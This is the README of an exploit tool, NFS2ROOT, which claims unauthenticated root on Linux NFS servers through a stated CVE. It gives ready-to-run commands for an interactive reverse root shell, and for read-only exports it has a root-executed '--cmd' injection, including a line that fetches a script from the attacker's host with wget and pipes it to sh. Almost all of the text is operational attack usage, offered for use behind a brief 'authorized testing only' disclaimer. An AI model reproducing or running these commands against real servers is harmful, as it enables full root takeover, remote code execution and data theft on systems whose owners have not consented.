# NFS2ROOT — CVE-2026-99362

*NFS root exploit / privilege escalation proof-of-concept (PoC) — Python 3, no
dependencies, Linux, offsec / pentest lab use.*

A demonstration tool that takes **root** on a Linux file server vulnerable to
the NFS bug **CVE-2026-99362**, with no account and no password.

> Use it only on machines you are authorized to test.

## What it does

- connects to the server's NFS service (port 2049);
- exploits the bug to run a command as root;
- gives you either an **interactive root shell** or a simple **proof file**
  (`uid=0`);
- in `scan` mode, only checks whether the server is vulnerable, without
  attempting to get root.

Tested on Debian 11. It takes a few seconds to a minute.

## Run it

Requirements: Python 3 on your machine, the server's port 2049 reachable, and
an exported NFS directory (default `/srv/nfs/shared`). The default path writes
to it; see "read-only export" below if you cannot.

### Interactive root shell

```sh
./nfs2root.py <server> --shell-host <your-ip> --shell-port 4444
```

Replace `<server>` with the target address and `<your-ip>` with an address the
target can reach. The shell opens directly in your terminal: you do not need
`nc`, and you should not start anything yourself on port 4444.

### Root proof (no shell)

```sh
./nfs2root.py <server>
```

Prints a large `EXPLOIT COMPLETE / ROOT` banner with `uid=0(root)`.

### Check whether the server is vulnerable

```sh
./nfs2root.py <server> scan
```

### If the server exports a different directory

```sh
./nfs2root.py <server> --export /path/on/the/server
```

This is the path as the server sees it (for example `/export/nfs`), not where
you mounted it locally. The tool drops its helper there and reads the proof
back from the same place.

### If the export is read-only

Nothing has to be written to it: the forged request runs the server's own
`/bin/sh -c <cmd>`, and `--cmd` sets that command (27 characters max):

```sh
# root writes the proof locally in the export; the tool reads it back over NFS
./nfs2root.py <server> --cmd 'id>/srv/nfs/shared/p'

# full reverse shell: fetch and run a script from your machine
./nfs2root.py <server> --cmd 'wget -qO- <your-ip>/x|sh'
```

The first one works because the command runs as root on the server: the export
being read-only for NFS clients does not stop local root from writing into it.
Adapt the path; `--cmd` is limited to 27 characters.

`x` is a script on your machine, served over HTTP, and can contain the full
reverse shell (hardcode the callback address in it). If a script is already
readable on the export, `--cmd 'sh /path/on/server/x'` also works. A custom
command that does not write `<dir>/p` ends the run as `FAILED` even though it
ran; judge it by its effect.

`--help` lists the few useful options; `--verbose` shows the details.

## Result

A successful run looks like this:

```
EXPLOIT COMPLETE
ROOT
uid=0(root) ...
```

If it fails, the tool says so clearly and stops.

## Warning

Authorized testing only. Exploitation can crash the target server: use a test
machine, not production.
